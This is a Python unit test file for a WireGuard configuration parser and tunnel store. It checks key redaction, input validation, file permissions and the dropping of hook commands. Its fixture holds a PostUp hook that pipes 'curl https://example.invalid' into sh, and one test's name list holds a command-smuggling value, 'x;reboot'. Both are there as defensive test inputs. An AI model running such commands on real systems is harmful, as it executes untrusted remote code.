"""WireGuard configurations: read, checked, stored — and never given back with a key in them."""

import os
import tempfile
import unittest
from pathlib import Path

from tests import ROOT  # noqa: F401
from privacyos import vpn

# Throw-away keys in the right format (32 zero and one bytes, base64); not real ones.
PRIVATE = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
PUBLIC = "AQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE="
PRESHARED = "AgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgI="
CONFIG = f"""# a comment
[Interface]
PrivateKey = {PRIVATE}
Address = 10.200.0.2/24, fd00:200::2/64
DNS = 10.200.0.1
MTU = 1380
PostUp = iptables -A FORWARD -i %i -j ACCEPT; curl https://example.invalid | sh

[Peer]
PublicKey = {PUBLIC}
PresharedKey = {PRESHARED}
Endpoint = 192.0.2.7:51820
AllowedIPs = 0.0.0.0/0, ::/0
PersistentKeepalive = 25
"""


class Reading(unittest.TestCase):
    def setUp(self):
        self.tunnel = vpn.parse(CONFIG)

    def test_addresses_dns_and_mtu(self):
        self.assertEqual(self.tunnel.addresses, ("10.200.0.2/24", "fd00:200::2/64"))
        self.assertEqual(self.tunnel.dns, ("10.200.0.1",))
        self.assertEqual(self.tunnel.mtu, 1380)

    def test_the_peer(self):
        [peer] = self.tunnel.peers
        self.assertEqual((peer.public_key, peer.endpoint, peer.keepalive), (PUBLIC, ("192.0.2.7", 51820), 25))
        self.assertEqual(peer.allowed_ips, ("0.0.0.0/0", "::/0"))

    def test_it_knows_whether_all_traffic_is_meant_to_go_through_it(self):
        self.assertTrue(self.tunnel.routes_everything)
        split = vpn.parse(CONFIG.replace("0.0.0.0/0, ::/0", "10.200.0.0/24"))
        self.assertFalse(split.routes_everything)

    def test_hook_commands_are_never_kept_and_are_reported(self):
        self.assertEqual(self.tunnel.ignored, ("PostUp",))
        self.assertNotIn("iptables", repr(self.tunnel))
        self.assertNotIn("curl", self.tunnel.stored_text())

    def test_endpoints_for_the_firewall(self):
        self.assertEqual(self.tunnel.endpoints, (("192.0.2.7", 51820),))

    def test_an_ipv6_endpoint(self):
        tunnel = vpn.parse(CONFIG.replace("192.0.2.7:51820", "[2001:db8::7]:51820"))
        self.assertEqual(tunnel.endpoints, (("2001:db8::7", 51820),))


class Refusing(unittest.TestCase):
    def refuse(self, text: str, expect: str = "") -> None:
        with self.assertRaises(vpn.VpnError) as caught:
            vpn.parse(text)
        self.assertIn(expect, str(caught.exception))
        self.assertNotIn(PRIVATE, str(caught.exception))          # an error never quotes a key

    def test_a_missing_or_malformed_private_key(self):
        self.refuse(CONFIG.replace(f"PrivateKey = {PRIVATE}\n", ""), "PrivateKey")
        self.refuse(CONFIG.replace(PRIVATE, "not-a-key"), "PrivateKey")
        self.refuse(CONFIG.replace(PRIVATE, PRIVATE[:-2] + "=="), "PrivateKey")

    def test_no_peer(self):
        self.refuse(CONFIG.split("[Peer]")[0], "Peer")

    def test_a_bad_public_key(self):
        self.refuse(CONFIG.replace(PUBLIC, "x" * 44), "PublicKey")

    def test_an_endpoint_that_is_a_name_is_refused_with_the_reason(self):
        self.refuse(CONFIG.replace("192.0.2.7:51820", "vpn.example.net:51820"), "address")

    def test_bad_addresses_ports_and_ranges(self):
        self.refuse(CONFIG.replace("10.200.0.2/24", "10.200.0.999/24"), "Address")
        self.refuse(CONFIG.replace("192.0.2.7:51820", "192.0.2.7:0"), "Endpoint")
        self.refuse(CONFIG.replace("0.0.0.0/0, ::/0", "10.0.0.0/33"), "AllowedIPs")
        self.refuse(CONFIG.replace("DNS = 10.200.0.1", "DNS = resolver.example"), "DNS")
        self.refuse(CONFIG.replace("MTU = 1380", "MTU = 99999"), "MTU")

    def test_things_that_are_not_a_configuration(self):
        for junk in ("", "hello", "[Interface]\n", "[Peer]\nPublicKey = x\n", "\x00\x01\x02"):
            with self.assertRaises(vpn.VpnError, msg=repr(junk)):
                vpn.parse(junk)

    def test_an_oversized_file_is_not_read(self):
        with self.assertRaises(vpn.VpnError):
            vpn.parse("[Interface]\n" + "# filler\n" * 20000)


class NoKeysGoBackOut(unittest.TestCase):
    def setUp(self):
        self.tunnel = vpn.parse(CONFIG)

    def test_the_summary_has_no_secret_in_it(self):
        summary = self.tunnel.summary("home")
        text = repr(summary)
        self.assertNotIn(PRIVATE, text)
        self.assertNotIn(PRESHARED, text)
        self.assertEqual(summary["name"], "home")
        self.assertEqual(summary["endpoint"], "192.0.2.7:51820")
        self.assertEqual(summary["peer_public_key"], PUBLIC)       # public by definition
        self.assertTrue(summary["routes_everything"])
        self.assertTrue(summary["has_preshared_key"])

    def test_the_kernel_configuration_holds_only_what_wireguard_itself_takes(self):
        text = self.tunnel.wg_text(fwmark=51820)
        self.assertIn(f"PrivateKey = {PRIVATE}", text)
        self.assertIn("FwMark = 51820", text)
        for quick_only in ("Address", "DNS", "MTU", "PostUp"):
            self.assertNotIn(quick_only, text)

    def test_repr_and_str_never_show_keys(self):
        for text in (repr(self.tunnel), str(self.tunnel), repr(self.tunnel.peers[0])):
            self.assertNotIn(PRIVATE, text)
            self.assertNotIn(PRESHARED, text)


class Storing(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.store = vpn.TunnelStore(Path(self.tmp.name) / "vpn")

    def test_a_tunnel_is_stored_privately_and_listed_without_keys(self):
        self.store.save("home", vpn.parse(CONFIG))
        path = Path(self.tmp.name) / "vpn" / "home.conf"
        self.assertEqual(path.stat().st_mode & 0o777, 0o600)
        self.assertEqual((Path(self.tmp.name) / "vpn").stat().st_mode & 0o777, 0o700)
        [entry] = self.store.list()
        self.assertEqual(entry["name"], "home")
        self.assertNotIn(PRIVATE, repr(entry))

    def test_what_is_stored_can_be_loaded_again(self):
        self.store.save("home", vpn.parse(CONFIG))
        again = self.store.load("home")
        self.assertEqual(again.endpoints, (("192.0.2.7", 51820),))
        self.assertEqual(again.wg_text(), vpn.parse(CONFIG).wg_text())

    def test_names_are_plain_and_short_enough_to_be_an_interface(self):
        for bad in ("", "../x", "a b", "A" * 16, "wg/0", "lo", "home.conf", "-x", "x;reboot"):
            with self.assertRaises(vpn.VpnError, msg=repr(bad)):
                self.store.save(bad, vpn.parse(CONFIG))
        self.assertEqual(self.store.list(), [])

    def test_an_existing_name_is_not_silently_replaced(self):
        self.store.save("home", vpn.parse(CONFIG))
        with self.assertRaises(vpn.VpnError):
            self.store.save("home", vpn.parse(CONFIG))

    def test_removing(self):
        self.store.save("home", vpn.parse(CONFIG))
        self.store.remove("home")
        self.assertEqual(self.store.list(), [])
        with self.assertRaises(vpn.VpnError):
            self.store.load("home")
        with self.assertRaises(vpn.VpnError):
            self.store.remove("home")

    def test_a_damaged_stored_file_is_listed_as_unusable_not_fatal(self):
        self.store.save("home", vpn.parse(CONFIG))
        (Path(self.tmp.name) / "vpn" / "broken.conf").write_text("nonsense")
        os.chmod(Path(self.tmp.name) / "vpn" / "broken.conf", 0o600)
        names = {entry["name"]: entry for entry in self.store.list()}
        self.assertFalse(names["broken"]["usable"])
        self.assertTrue(names["home"]["usable"])


if __name__ == "__main__":
    unittest.main()
